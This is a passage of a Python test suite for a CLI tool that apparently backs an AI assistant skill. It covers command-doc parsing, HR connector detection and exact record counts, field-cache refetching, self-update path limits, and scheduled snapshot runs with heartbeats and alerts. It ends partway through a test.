    import contextlib, glob, io, shlex
    root = os.path.dirname(HERE)
    parser = m.build_parser()
    verbs = set(parser._subparsers._group_actions[0].choices)
    files = [os.path.join(root, f) for f in ("SKILL.md", "README.md", "README.public.md")]
    files += sorted(glob.glob(os.path.join(root, "references", "*.md")))
    stop = {"|", ">", ">>", "&&", "||", ";", "2>&1", "2>"}
    checked, bad = 0, []
    for path in files:
        if not os.path.exists(path):
            continue
        with open(path, encoding="utf-8") as f:
            lines = f.read().splitlines()
        for lineno, line in enumerate(lines, 1):
            for mt in re.finditer(r"meridian\.py\s+([^`\n]+)", line):
                try:
                    toks = shlex.split(mt.group(1).strip(), posix=True)
                except ValueError:
                    continue
                cut = []
                for t in toks:
                    if t in stop or t.startswith((">", "|", "#")):
                        break
                    cut.append(t)
                if not cut or cut[0] not in verbs or any(
                        "<" in t or "[" in t or "..." in t or "\u2026" in t or t in ("-h", "--help") for t in cut):
                    continue
                # main() expands `--args-file PATH` before argparse runs, and a documented PATH is a
                # placeholder, so drop the pair here as the parser itself never sees it.
                cut = [t for i, t in enumerate(cut)
                       if t != "--args-file" and not (i and cut[i - 1] == "--args-file")]
                checked += 1
                err = io.StringIO()
                try:
                    with contextlib.redirect_stderr(err), contextlib.redirect_stdout(io.StringIO()):
                        parser.parse_args(cut)
                except SystemExit:
                    msg = err.getvalue().strip().splitlines()[-1] if err.getvalue().strip() else ""
                    if "the following arguments are required" not in msg:
                        bad.append("%s:%d `%s` -> %s" % (os.path.relpath(path, root), lineno, " ".join(cut), msg))
    check("the docs show commands to check", checked > 50, True)
    check("every documented command parses (no unknown flags or bad values)", bad, [])


def test_hr_sources(m, monkeypatch):
    """`hr` answers "do we have HR data?" from configured connectors and exact counts, never a sample.

    Three things together made the skill tell users with an HR connector enabled that they had no HR
    data: Meridian files HR systems under Identity Access Management beside Okta, the product and data
    names diverge (Dayforce is bridge `ceridian`, records `dayforce_employee`), and `summary --by
    sourcetype` samples values, so a small HR source behind a large one never shows. The verb takes all
    three out of the model's hands. The negative space matters most: only `none_configured` may mean
    "no HR system", and only when the profiles were actually read.
    """
    real_summarize = m.summarize_connectors
    secret = "hunter2-dayforce-secret"

    def prof(connector, bridge, services, profile="Prod"):
        return {"connector": connector, "bridge": bridge, "profile": profile,
                "group": "Identity Access Management",
                "services": [{"service": s, "enabled": on, "testStatus": "SUCCESS", "message": ""}
                             for s, on in services]}

    state = {"profiles": [], "counts": {}, "calls": [], "health": "ok"}

    def fake_profiles():
        if isinstance(state["profiles"], Exception):
            raise state["profiles"]
        return list(state["profiles"]), {secret}

    def fake_summary(brief=True, refresh=False, **k):
        state["summaryProfiles"] = k.get("fetched_profiles")
        return {"connectors": [{"connector": p["connector"], "profile": p["profile"],
                                "health": state["health"],
                                "lastIngest": {"status": "Error", "records": 0}}
                               for p in state["profiles"]]}

    def fake_call(method, endpoint, body=None, retries=1):
        vals = tuple(sorted(c["value"] for c in body["query"][0]))
        state["calls"].append(vals)
        v = state["counts"].get(vals, 0)
        if isinstance(v, Exception):
            raise v
        return {"totalRecords": v}

    fields = {"Owner_Manager": "String", "Dayforce_Department_SmartLabel": "String",
              "alias_dayforce_employee_displayName": "String", "alias_okta_user_Owner_Manager": "String",
              "Message_Usage_Adapter": "String", "Workday_Status_SmartLabel": "String"}
    monkeypatch.setattr(m, "_fetch_connector_profiles", fake_profiles)
    monkeypatch.setattr(m, "summarize_connectors", fake_summary)
    monkeypatch.setattr(m, "call", fake_call)
    monkeypatch.setattr(m, "load_field_map", lambda t, allow_fetch=True: dict(fields))
    monkeypatch.setattr(m, "_refetch_field_map", lambda t: False)
    # 1. an unreadable profile endpoint is unknown -- the one case that must never read as "none"
    state["profiles"] = RuntimeError("HTTP 403: Forbidden")
    r = m.hr_sources()
    check("unreadable profiles are unknown, not none", (r["state"], r["userRecords"]), ("unknown", None))
    check("... and the summary says unknown is not none", "not the same as none" in r["summary"], True)

    # 2. only an IdP configured: none, and only because the profiles WERE read
    state["profiles"] = [prof("Okta SSO", "okta", [("okta_user", True)])]
    r = m.hr_sources()
    check("an IdP alone is none_configured", (r["state"], r["systems"], r["where"]),
          ("none_configured", [], None))
    check("... noting the IdP may still fill manager and department", "identity provider" in r["summary"], True)
    check("... and making no count query", state["calls"], [])

    # 3. Dayforce: catalog bridge `ceridian`, data `dayforce_employee`, nothing delivered
    state["profiles"] = [prof("Dayforce", "ceridian", [("dayforce_employee", True)])]
    state["counts"], state["health"] = {("dayforce_employee",): 0}, "degraded"
    r = m.hr_sources()
    s = r["systems"][0]
    check("Dayforce is recognised by its bridge name", (s["system"], s["bridge"]), ("Dayforce", "ceridian"))
    check("configured but empty is configured_no_data, never none", r["state"], "configured_no_data")
    check("... carrying the connector's health and last run",
          (s["health"], s["lastIngest"]["status"]), ("degraded", "Error"))
    check("... and the exact --where for its records", r["where"], "sourcetype match List dayforce_employee")
    check("its sourcetype is counted exactly", s["sourcetypes"],
          [{"sourcetype": "dayforce_employee", "userRecords": 0}])

    # 4. two HR systems and an IdP: a person in both HR systems is ONE record
    state["profiles"] = [prof("Dayforce", "ceridian", [("dayforce_employee", True)]),
                         prof("BambooHR", "bamboohr", [("bamboohr_employee", True), ("bamboohr_extra", False)]),
                         prof("Okta SSO", "okta", [("okta_user", True)])]
    state["counts"] = {("dayforce_employee",): 700, ("bamboohr_employee",): 400,
                       ("bamboohr_employee", "dayforce_employee"): 900}
    state["health"], state["calls"] = "ok", []
    r = m.hr_sources()
    check("data from either system is has_data", r["state"], "has_data")
    check("the total is the de-duplicated OR count, not 700 + 400", r["userRecords"], 900)
    check("... and the summary states that total", "900 user records" in r["summary"], True)
    check("the IdP is not counted as an HR system", sorted(x["system"] for x in r["systems"]),
          ["BambooHR", "Dayforce"])
    check("a disabled service is reported but never counted",
          ([x["servicesDisabled"] for x in r["systems"] if x["system"] == "BambooHR"],
           any("bamboohr_extra" in c for c in state["calls"])), ([1], False))
    check("the --where covers every HR sourcetype", r["where"],
          "sourcetype in List dayforce_employee,bamboohr_employee")
    check("HR fields: the source's alias copies and HR-named SmartLabels, nothing else", r["hrFields"],
          ["Dayforce_Department_SmartLabel", "Workday_Status_SmartLabel",
           "alias_dayforce_employee_displayName"])
    check("no credential value reaches the output", secret in json.dumps(r), False)
    check("the profiles hr read are handed to the connector summary, not fetched twice",
          state.get("summaryProfiles"), (state["profiles"], {secret}))

    # ...and summarize_connectors, given them, really doesn't read the profile endpoint.
    reads = []
    runs_empty = lambda: ({}, [], [], False)          # noqa: E731
    with monkeypatch.context() as mp:
        mp.setattr(m, "_fetch_connector_profiles", lambda: reads.append(1) or ([], set()))
        mp.setattr(m, "_fetch_connector_runs", runs_empty)
        mp.setenv("MERIDIAN_NO_CACHE", "1")
        got = real_summarize(brief=False, refresh=True, fetched_profiles=([], {secret}))
        check("... summarize_connectors uses the given profiles and makes no profile read",
              (reads, got["fetched"].get("profiles")), ([], "ok"))
        real_summarize(brief=False, refresh=True)
        check("... and without them still reads the endpoint itself", reads, [1])
    state["health"] = "failing"
    r = m.hr_sources()
    check("data from a failing connector is flagged as possibly stale", "may be stale" in r["summary"], True)

    # 5. a failed count with nothing positive is unknown, never a zero
    state["profiles"] = [prof("Dayforce", "ceridian", [("dayforce_employee", True)])]
    state["counts"] = {("dayforce_employee",): RuntimeError("HTTP 500: boom")}
    r = m.hr_sources()
    check("a failed count is unknown, not configured_no_data", (r["state"], r["userRecords"]), ("unknown", None))
    check("... keeping the error on the row", "HTTP 500" in r["systems"][0]["sourcetypes"][0]["error"], True)

    # 6. configured with every service switched off
    state["profiles"] = [prof("Workday", "workday", [("workday_worker", False)])]
    state["counts"], state["calls"] = {}, []
    r = m.hr_sources()
    check("every service off is configured_disabled, with no count query",
          (r["state"], state["calls"]), ("configured_disabled", []))

    # 7. a recognised product under a bridge name the list has not seen yet
    state["profiles"] = [prof("UKG", "ukg_ready_v2", [("ukg_employee", True)])]
    state["counts"] = {("ukg_employee",): 3}
    r = m.hr_sources()
    check("recognised by display name when the bridge is new",
          (r["state"], r["systems"][0]["system"]), ("has_data", "UKG"))


def test_field_cache_refetch(m, monkeypatch, tmp_path):
    """A cached field map that misses a name re-reads the metadata once before calling it missing.

    The disk cache never expired, so a field that appeared after it was written was refused as
    "doesn't exist" by every verb. Enabling a connector is exactly what adds fields -- an HR connector
    brings its `alias_<sourcetype>_*` copies and the customer's SmartLabels for it -- so the skill told
    users their newly connected HR system's fields did not exist. Measured live: the cache was two
    fields short, both the HR source's. Bounded to one metadata call per table per process, so a
    run of typos costs one call, not one each.
    """
    monkeypatch.setattr(m, "_FIELD_MAP", dict(m._FIELD_MAP))
    monkeypatch.setattr(m, "_FIELD_MAP_LIVE", set(m._FIELD_MAP_LIVE))
    monkeypatch.setattr(m, "_FIELD_MAP_DISK", set(m._FIELD_MAP_DISK))
    tmp = str(tmp_path)
    calls, dropped = [], []
    api = {"user": [{"fieldName": "Owner_Manager", "dataType": "String"},
                    {"fieldName": "alias_dayforce_employee_displayName", "dataType": "String"}]}

    def fake_call(method, endpoint, body=None, retries=1):
        calls.append(endpoint)
        if api.get("fail"):
            raise RuntimeError("HTTP 403: Forbidden")
        return {"metadata": api["user"]}

    monkeypatch.setattr(m, "CFG_DIR", tmp)
    monkeypatch.setattr(m, "call", fake_call)
    monkeypatch.setattr(m, "load_config", lambda: ("s.example", "tok", None))
    monkeypatch.setattr(m, "drop_labels_cache", lambda: dropped.append("labels") or True)
    monkeypatch.setattr(m, "drop_rescache", lambda: dropped.append("rescache") or True)
    cached = [{"fieldName": "Owner_Manager", "dataType": "String"}]

    def reset():
        m._FIELD_MAP.clear()
        m._FIELD_MAP_LIVE.clear()
        m._FIELD_MAP_DISK.clear()
        del calls[:], dropped[:]
        with open(m._fields_path(), "w", encoding="utf-8") as f:
            json.dump({"fqdn": "s.example", "user": cached}, f)

    # the cache predates the HR connector: it knows Owner_Manager only
    reset()
    check("a field added after the cache was written is accepted",
          m.field_problem("user", "alias_dayforce_employee_displayName"), None)
    check("... at the cost of one metadata call", calls, ["/CMDB/v2/data/metadata/user"])
    check("... dropping the caches derived from metadata", sorted(dropped), ["labels", "rescache"])
    with open(m._fields_path(), encoding="utf-8") as f:
        check("... and the disk cache now holds it",
              "alias_dayforce_employee_displayName" in {x["fieldName"] for x in json.load(f)["user"]}, True)

    # a typo: still refused, after exactly one refetch however many typos follow
    reset()
    api["user"] = list(cached)
    p1, p2 = m.field_problem("user", "Owner_Mnager"), m.field_problem("user", "Owner_Mangr")
    check("a real typo is still refused, with the suggestion",
          (p1 is not None and "Owner_Manager" in p1, p2 is not None), (True, True))
    check("... after one refetch, not one per query", len(calls), 1)
    check("... and an unchanged field set drops no cache", dropped, [])

    # metadata unreachable on refetch: the cached answer stands, and it is not retried per query
    reset()
    api["fail"] = True
    p1, p2 = m.field_problem("user", "Owner_Mnager"), m.field_problem("user", "Nope")
    check("an unreachable refetch still refuses from the cache", (p1 is not None, p2 is not None), (True, True))
    check("... trying the endpoint once", len(calls), 1)
    api.pop("fail")

    # a field the cache already has costs nothing
    reset()
    check("a known field makes no call", (m.field_problem("user", "Owner_Manager"), calls), (None, []))

    # a cold start with no disk cache fetches exactly once, even when a name then misses
    reset()
    os.remove(m._fields_path())
    m.field_problem("user", "Not_There")
    check("a cold start fetches once, not a second time for the miss", len(calls), 1)

    # a map placed in the memo (not read from disk) is never refetched: this is what keeps the
    # offline suite offline, since other tests inject a map and then probe a misspelt field
    reset()
    m._FIELD_MAP["user"] = {"Owner_Manager": "String"}
    monkeypatch.setattr(m, "call",
                        lambda *a, **k: (_ for _ in ()).throw(AssertionError("network reached from a memo map")))
    check("an injected map is judged as given, with no call",
          "Did you mean" in (m.field_problem("user", "Owner_Mnager") or ""), True)
    monkeypatch.setattr(m, "call", fake_call)


def test_selfupdate_followups(m, monkeypatch, tmp_path):
    """Two defects found verifying v2.26.0 end to end, both on the self-update path.

    1. A cached check reported ANOTHER install's commit and folder. The cache is one file per user,
       keyed on repo + version, and the cached record was returned whole -- so a second install of
       the same version reported the first one's `installedCommit`/`installDir` until --force.
    2. A deep install folder failed its update on Windows with a bare "No such file or directory":
       staging sat 37 chars deeper than the install, and a staged font path reached 263 chars against
       a 260 limit. Now staging is shallower, and a path that cannot fit is refused before a byte is
       extracted, with a reason that says what to do.
    """

    def fake(version):
        def _f(repo):
            return {"version": version, "tag": "v" + version,
                    "assetName": "meridiancs.v%s.skill.zip" % version,
                    "assetUrl": "https://github.com/o/r/releases/download/v%s/x.skill.zip" % version,
                    "assetSize": 1234,
                    "sigUrl": "https://github.com/o/r/releases/download/v%s/x.skill.zip.sig" % version}
        return _f

    def stamp(install, commit):
        path = os.path.join(install, "VERSION.json")
        with open(path, encoding="utf-8") as f:
            rec = json.load(f)
        rec["commit"] = commit
        with open(path, "w", encoding="utf-8") as f:
            json.dump(rec, f)

    monkeypatch.setenv("MERIDIAN_UPDATE_REPO", "jwood25/meridiancs-public")
    # --- 1. two installs of one version share the cache, never each other's identity ----------
    tmp = tempfile.mkdtemp(dir=tmp_path)
    a = _su_install(os.path.join(tmp, "a"), "2.26.0")
    b = _su_install(os.path.join(tmp, "b"), "2.26.0")
    stamp(a, "aaaa1111")
    stamp(b, "bbbb2222")
    monkeypatch.setattr(m, "latest_release", fake("2.26.0"), raising=False)
    _su_env(monkeypatch, m, a, tmp)
    first = m.check_update(force=True)
    _su_env(monkeypatch, m, b, tmp)
    monkeypatch.setattr(m, "latest_release",
                        lambda repo: (_ for _ in ()).throw(AssertionError("cache should answer")), raising=False)
    second = m.check_update()
    check("the first install checks over the network", (first.get("checkedVia"), first.get("installedCommit")),
          ("network", "aaaa1111"))
    check("a second install of the same version is answered from the shared cache",
          second.get("checkedVia"), "cache")
    check("...but reports its OWN commit", second.get("installedCommit"), "bbbb2222")
    check("...and its own folder", second.get("installDir"), os.path.realpath(b))
    check("...while the feed facts still come from the cache",
          (second.get("state"), second.get("latestVersion")), ("current", "2.26.0"))
    shutil.rmtree(tmp, ignore_errors=True)

    # --- 2. a deep install is refused before extraction, a normal one still updates -----------
    font = {"meridiancs/assets/fonts/SpaceGrotesk-Bold.ttf": "x"}
    monkeypatch.setattr(m, "_long_paths_enabled",
                        lambda: False, raising=False)  # the Windows default, forced on every platform

    tmp = tempfile.mkdtemp(dir=tmp_path)
    # Deep enough that STAGED paths pass 259 chars while every INSTALLED path still fits, which
    # is exactly the v2.26.0 case: the install works, only its update cannot.
    target = 259 - len("/assets/fonts/SpaceGrotesk-Bold.ttf") - 4
    root = os.path.join(tmp, "d")
    while len(os.path.join(root, "skills", "meridiancs")) < target - 12:
        root = os.path.join(root, "deepfolder")
    install = _su_install(root, "2.25.0")
    installed = len(os.path.join(os.path.realpath(install), "assets", "fonts", "SpaceGrotesk-Bold.ttf"))
    staged = installed + len(m.UPDATE_STAGING_PREFIX) + 8 + len("/unpacked/")
    check("fixture: the installed path fits and the staged one does not",
          (installed <= m.WINDOWS_MAX_PATH, staged > m.WINDOWS_MAX_PATH), (True, True))
    pkg = _su_package(tmp, "2.26.0", extra=font)
    monkeypatch.setattr(m, "latest_release", fake("2.26.0"), raising=False)
    monkeypatch.setattr(m, "_download_asset", _su_fetch(pkg), raising=False)
    _su_env(monkeypatch, m, install, tmp)
    err = ""
    try:
        m.apply_update(m.check_update(force=True))
    except Exception as e:  # noqa
        err = str(e)
    check("an update whose staged paths cannot fit is refused", "too deep" in err, True)
    check("...saying how long the path is and what to do",
          ("characters" in err, "LongPathsEnabled" in err), (True, True))
    with open(os.path.join(install, "VERSION.json"), encoding="utf-8") as f:
        check("...leaving the install untouched", json.load(f)["version"], "2.25.0")
    check("...and nothing staged beside it",
          [d for d in os.listdir(os.path.dirname(install)) if d.startswith(m.UPDATE_STAGING_PREFIX)], [])

    tmp = tempfile.mkdtemp(dir=tmp_path)
    install = _su_install(tmp, "2.25.0")
    pkg = _su_package(tmp, "2.26.0", extra=font)
    monkeypatch.setattr(m, "_download_asset", _su_fetch(pkg), raising=False)
    _su_env(monkeypatch, m, install, tmp)
    res = m.apply_update(m.check_update(force=True))
    check("a normal-depth install still updates with the check in force",
          (res.get("applied"), res.get("toVersion")), (True, "2.26.0"))


# --- Scheduled collection (`schedule run` / `show` / `status`) -----------------------------------

_SCHED_ENV = ("MERIDIAN_FQDN", "MERIDIAN_API_TOKEN", "MERIDIAN_ACTION_TOKEN", "MERIDIAN_CA_BUNDLE",
              "MERIDIAN_INSECURE_TLS", "MERIDIAN_ALERT_SLACK_WEBHOOK", "MERIDIAN_ALERT_TEAMS_WEBHOOK",
              "MERIDIAN_ALERT_EMAIL_SMTP_HOST", "MERIDIAN_ALERT_EMAIL_TO")


def _sched_home(m, monkeypatch, tmp_path, fqdn="demo.example.com", **cfg):
    """An isolated ~/.meridian holding one saved stack, and none of the operator's environment."""
    d = tempfile.mkdtemp(prefix="sched-", dir=tmp_path)
    monkeypatch.setattr(m, "CFG_DIR", d)
    monkeypatch.setattr(m, "CFG_PATH", os.path.join(d, "config.json"))
    monkeypatch.setattr(m, "STACKS_PATH", os.path.join(d, "stacks.json"))
    monkeypatch.setattr(m, "HOME", str(tmp_path))
    monkeypatch.setattr(m, "_CFG_CACHE", None)
    for v in _SCHED_ENV:
        monkeypatch.delenv(v, raising=False)
    doc = {"fqdn": fqdn, "api_token": "tok-0000-1234"}
    doc.update(cfg)
    with open(os.path.join(d, "config.json"), "w", encoding="utf-8") as f:
        json.dump(doc, f)
    return d


def _sched_digest(m, monkeypatch, fqdn="demo.example.com"):
    def fake(*a, **k):
        d = _snap_digest()
        d["stack"] = fqdn
        return d
    monkeypatch.setattr(m, "build_digest", fake)


def _hb(m, fqdn):
    return m.load_heartbeat(m._heartbeat_path(fqdn))


def test_schedule_run(m, monkeypatch, tmp_path):
    """`schedule run` is what an OS scheduler runs unattended, so its record of each run is the only
    way anyone learns it stopped working. Pinned: a heartbeat pair on every path, including die() and
    a crash; a run on the wrong stack, or with an address and token from different places, writes
    nothing; and "written" is judged from the history file, so a failure after the append can't hide
    a snapshot that landed (or invent one that didn't)."""
    # --- a clean run --------------------------------------------------------------------------
    d = _sched_home(m, monkeypatch, tmp_path)
    _sched_digest(m, monkeypatch)
    res = m.schedule_run("demo.example.com")
    check("a clean run exits 0", (res["exit"], res["ok"], res["snapshotWritten"]), (0, True, True))
    hb = _hb(m, "demo.example.com")
    check("...and records a started and a finished line for the same run",
          [(e["event"], e["run"] == res["run"]) for e in hb], [("started", True), ("finished", True)])
    check("...carrying the cadence status needs", hb[-1].get("cadence"), "daily")
    check("...and one snapshot in the job's own history",
          len(m.load_snapshots(os.path.join(d, "snapshots.demo.example.com.jsonl"))[0]), 1)
    check("...with no rules, alerts say so rather than nothing", res.get("alerts"), {"rules": 0})
    history = os.path.join(d, "snapshots.demo.example.com.jsonl")
    check("...and the snapshot carries the run that wrote it",
          m.load_snapshots(history)[0][-1].get("run"), res["run"])
    m.take_snapshot(digest=m.build_digest())
    check("a snapshot taken by hand carries no run", "run" in m.load_snapshots(history)[0][-1], False)

    # --- the clock steps back mid-run -----------------------------------------------------------
    # A scheduler's host has its clock corrected as a matter of course. "Written" used to compare the
    # snapshot's takenAt with the run's start, two wall-clock strings at one-second resolution, so a
    # step back of a few milliseconds across a second boundary reported a written snapshot as missing
    # (seen once in CI, on a run where every other check passed), and a larger step credited a run
    # with an earlier run's snapshot.
    import time as _real

    class _Clock:
        """meridian's view of `time`. Every reading is `shift` seconds off; with `first`, the first
        reading is taken 2 ms past a second boundary and the rest `shift` away from that."""

        def __init__(self, shift, first=False):
            self.shift, self.first, self.n = shift, first, 0
            self.base = float(int(_real.time())) + 0.002

        def time(self):
            self.n += 1
            if not self.first:
                return _real.time() + self.shift
            return self.base if self.n == 1 else self.base + self.shift + 0.0001 * self.n

        def gmtime(self, t=None):
            return _real.gmtime(self.time() if t is None else t)

        def __getattr__(self, name):
            return getattr(_real, name)

    for label, back in [("5 ms across a second boundary", 0.005), ("an hour", 3600.0)]:
        _sched_home(m, monkeypatch, tmp_path)
        _sched_digest(m, monkeypatch)
        with monkeypatch.context() as mp:
            mp.setattr(m, "time", _Clock(-back, first=True))
            res = m.schedule_run("demo.example.com")
        check("clock back %s: the snapshot the run wrote is still reported written" % label,
              (res["exit"], res["ok"], res["snapshotWritten"]), (0, True, True))
        check("...and its duration is not negative", res["durationS"] >= 0, True)

    # The other direction. An earlier run's snapshot is in the file, the clock is then set back an
    # hour, and a run that appends nothing must not be credited with it.
    _sched_home(m, monkeypatch, tmp_path)
    _sched_digest(m, monkeypatch)
    earlier = m.schedule_run("demo.example.com")
    with monkeypatch.context() as mp:
        mp.setattr(m, "time", _Clock(-3600.0))
        mp.setattr(m, "take_snapshot", lambda *a, **k: {"written": True, "stackDate": "2026-08-05"})
        res = m.schedule_run("demo.example.com")
    check("clock back an hour: an earlier run's snapshot is not credited to a run that wrote none",
          (earlier["snapshotWritten"], res["snapshotWritten"], res["exit"]), (True, False, 1))

    # At the retention cap every append also drops the oldest record, so the file is the same length
    # afterwards, and with a stubbed digest the records are the same too. The run id still tells them apart.
    d = _sched_home(m, monkeypatch, tmp_path)
    _sched_digest(m, monkeypatch)
    with monkeypatch.context() as mp:
        mp.setattr(m, "SNAPSHOT_MAX_RECORDS", 2)
        runs = [m.schedule_run("demo.example.com") for _ in range(4)]
    check("at the retention cap each run still finds its own snapshot",
          [r["snapshotWritten"] for r in runs], [True] * 4)
    check("...with the history held at the cap",
          len(m.load_snapshots(os.path.join(d, "snapshots.demo.example.com.jsonl"))[0]), 2)

    # --- the wrong stack is refused, and nothing is written anywhere ----------------------------
    d = _sched_home(m, monkeypatch, tmp_path, fqdn="other.example.com")
    _sched_digest(m, monkeypatch, "other.example.com")
    res = m.schedule_run("demo.example.com")
    check("a job for another stack is refused", (res["exit"], res.get("refused")), (1, True))
    check("...naming both stacks",
          ("other.example.com" in res["error"], "demo.example.com" in res["error"]), (True, True))
    check("...writing no snapshot for either", [f for f in os.listdir(d) if f.startswith("snapshots.")], [])
    check("...and the refusal lands in the job's heartbeat, not the active stack's",
          (len(_hb(m, "demo.example.com")), len(_hb(m, "other.example.com"))), (2, 0))

    # --- an address and a token from different places are refused -------------------------------
    d = _sched_home(m, monkeypatch, tmp_path, fqdn="other.example.com")
    _sched_digest(m, monkeypatch)
    monkeypatch.setenv("MERIDIAN_FQDN", "demo.example.com")
    res = m.schedule_run("demo.example.com")
    check("an env address with a config token is refused, though the address matches",
          (res["exit"], res.get("refused"), "token" in res["error"]), (1, True, True))
    monkeypatch.delenv("MERIDIAN_FQDN")

    # --- a crash, and a die(), still finish the heartbeat ----------------------------------------
    for label, boom, want in [
            ("an exception", lambda *a, **k: (_ for _ in ()).throw(RuntimeError("stack timed out")),
             "stack timed out"),
            ("a die()", lambda *a, **k: m.die("HTTP 401: token rejected"), "HTTP 401: token rejected")]:
        _sched_home(m, monkeypatch, tmp_path)
        monkeypatch.setattr(m, "build_digest", boom)
        import contextlib, io
        with contextlib.redirect_stderr(io.StringIO()):
            res = m.schedule_run("demo.example.com")
        hb = _hb(m, "demo.example.com")
        check("%s still writes the finished line" % label, [e["event"] for e in hb], ["started", "finished"])
        check("...with the reason, and exit 1", (hb[-1].get("error"), hb[-1]["exit"]), (want, 1))

    # --- a failure after the append reports the snapshot it wrote ----------------------------
    _sched_home(m, monkeypatch, tmp_path)
    _sched_digest(m, monkeypatch)

    def alerts_crash(problems):
        raise RuntimeError("alert step crashed")
    monkeypatch.setattr(m, "_schedule_alerts", alerts_crash)
    res = m.schedule_run("demo.example.com")
    check("a crash after the append is 'written with problems', not 'nothing written'",
          (res["exit"], res["snapshotWritten"], res.get("error")), (3, True, "alert step crashed"))

    # --- written is read from the history file, in both directions ---------------------------
    real = m.take_snapshot

    def appended_then_crashed(*a, **k):
        real(*a, **k)
        raise RuntimeError("stderr write failed after the append")
    _sched_home(m, monkeypatch, tmp_path)
    _sched_digest(m, monkeypatch)
    monkeypatch.setattr(m, "take_snapshot", appended_then_crashed)
    res = m.schedule_run("demo.example.com")
    check("a snapshot that landed before a crash is reported written",
          (res["snapshotWritten"], res["exit"]), (True, 3))
    _sched_home(m, monkeypatch, tmp_path)
    monkeypatch.setattr(m, "take_snapshot", lambda *a, **k: {"written": True, "stackDate": "2026-08-05"})
    res = m.schedule_run("demo.example.com")
    check("...and a return value claiming one that never landed is not",
          (res["snapshotWritten"], res["exit"]), (False, 1))


def test_schedule_run_alerts(m, monkeypatch, tmp_path):
    """A scheduler does not inherit the shell where webhook variables were exported, so the likeliest
    first failure of a scheduled alert is a firing rule with nowhere to go. That must be loud (exit 3,
    a named reason), and a corrupt rules file must not cost the run its snapshot."""
    _sched_home(m, monkeypatch, tmp_path)
    _sched_digest(m, monkeypatch)
    monkeypatch.setattr(m, "load_alerts", lambda: [{"name": "kev-ceiling"}])
    monkeypatch.setattr(m, "_current_alert_verdict",
                        lambda *a, **k: {"summary": {"rules": 1, "firing": 1, "unevaluable": 0},
                                         "stackDate": "2026-08-05"})
    monkeypatch.setattr(m, "deliver_alerts", lambda v, **k: {
        "changed": True, "configured": {"slack": False, "teams": False, "email": False},
        "sent": {}, "skipped": {}})
    res = m.schedule_run("demo.example.com")
    a = res.get("alerts") or {}
    check("firing with no target in the job's environment exits 3", (res["exit"], res["snapshotWritten"]),
          (3, True))
    check("...naming why nothing was sent", "environment" in (a.get("notSentReason") or ""), True)
    check("...and listing it as a problem", any("not sent" in p for p in res.get("problems", [])), True)

    monkeypatch.setattr(m, "_current_alert_verdict",
                        lambda *a, **k: {"summary": {"rules": 1, "firing": 0, "unevaluable": 0},
                                         "stackDate": "2026-08-05"})
    res = m.schedule_run("demo.example.com")
    check("nothing firing and no targets is noted, not a failed run (found live: the first evaluation "
          "is a change, and a stack read only with `alerts eval` would fail every run)",
          (res["exit"], bool(res["alerts"].get("notSentReason"))), (0, True))

    monkeypatch.setattr(m, "deliver_alerts", lambda v, **k: {
        "changed": True, "configured": {"slack": True}, "sent": {"slack": {"status": 200}}})
    res = m.schedule_run("demo.example.com")
    check("delivered, the same run is clean", (res["exit"], res["alerts"]["sent"]), (0, ["slack"]))

    def corrupt():
        raise RuntimeError("the alert rules file could not be read")
    monkeypatch.setattr(m, "load_alerts", corrupt)
    res = m.schedule_run("demo.example.com")
    check("an unreadable rules file keeps the snapshot and exits 3",
          (res["exit"], res["snapshotWritten"]), (3, True))
    check("...and names the file problem", any("rules file" in p for p in res.get("problems", [])), True)


def test_schedule_heartbeat_trim(m, monkeypatch, tmp_path):
    _sched_home(m, monkeypatch, tmp_path)
    monkeypatch.setattr(m, "HEARTBEAT_MAX_LINES", 5)
    for i in range(8):
        m._append_heartbeat("demo.example.com", {"event": "finished", "n": i})
    check("the heartbeat is capped, keeping the newest lines",
          [e["n"] for e in _hb(m, "demo.example.com")], [3, 4, 5, 6, 7])


def test_schedule_pythonw_streams(tmp_path):
    """pythonw.exe starts with no stdout or stderr. print() to None is a no-op, but this file writes
    to sys.stderr directly, and one of those writes runs after a snapshot is appended -- so without
    the redirect a run that wrote history reports that it hadn't."""
    code = ("import sys, importlib.util\n"
            "sys.stdout = None\nsys.stderr = None\n"
            "spec = importlib.util.spec_from_file_location('meridian', %r)\n"
            "mod = importlib.util.module_from_spec(spec); spec.loader.exec_module(mod)\n"
            "sys.stderr.write('stderr-reached\\n'); sys.stderr.flush()\n"
            "print('stdout-reached'); sys.stdout.flush()\n" % MERIDIAN_PY)
    env = dict(os.environ, HOME=str(tmp_path), USERPROFILE=str(tmp_path))
    p = subprocess.run([sys.executable, "-c", code], env=env, capture_output=True, text=True, timeout=60)
    check("importing with no streams does not crash", (p.returncode, p.stderr), (0, ""))
    log = os.path.join(str(tmp_path), ".meridian", "schedule", "run.log")
    body = open(log, encoding="utf-8").read() if os.path.exists(log) else ""
    check("...and both streams land in the owner-only run log",
          ("stderr-reached" in body, "stdout-reached" in body), (True, True))


def test_schedule_show(m, monkeypatch, tmp_path):
    """The definitions are what decide whether a schedule ever runs, so each OS's is parsed rather
    than grepped, with paths chosen to break naive quoting. Also pinned: nothing is registered, macOS
    files never go where launchd would load them by itself, and the command a task will call keeps
    parsing -- a registered task outlives the release that created it."""
    import plistlib
    import xml.etree.ElementTree as ET
    # --- Windows XML, built directly with hostile paths -------------------------------------
    py = "C:\\Program Files\\Py & Co\\pythonw.exe"
    args = ["C:\\Users\\A B\\skill\\scripts\\meridian.py", "schedule", "run", "--expect-stack",
            "demo.example.com", "--cadence", "daily", "--entities", "C:\\trailing slash\\"]
    home = "C:\\Users\\A B"
    xml = m._task_xml("meridiancs-snapshot-demo.example.com", py, args, home, (9, 0), None,
                      "EXAMPLE\\someone", datetime.datetime(2026, 10, 2, 9, 0))
    ns = {"t": "http://schemas.microsoft.com/windows/2004/02/mit/task"}
    root = ET.fromstring(xml.encode("utf-16"))
    s = {c.tag.split("}")[1]: c.text for c in root.find("t:Settings", ns)}
    check("the battery default that skips runs is off", s.get("DisallowStartIfOnBatteries"), "false")
    check("...and so is the one that kills a run mid-flight", s.get("StopIfGoingOnBatteries"), "false")
    check("a run missed while asleep catches up", s.get("StartWhenAvailable"), "true")
    check("overlapping runs are not started", s.get("MultipleInstancesPolicy"), "IgnoreNew")
    check("the time limit matches what `status` calls killed",
          s.get("ExecutionTimeLimit"), "PT%dM" % (m.SCHEDULE_TIME_LIMIT_S // 60))
    check("no password is stored",
          root.find("t:Principals/t:Principal/t:LogonType", ns).text, "InteractiveToken")
    ex = root.find("t:Actions/t:Exec", ns)
    check("the working directory is home, never the install dir (WinError 32 on self-update)",
          ex.find("t:WorkingDirectory", ns).text, home)
    check("an interpreter path with spaces and & survives, quoted",
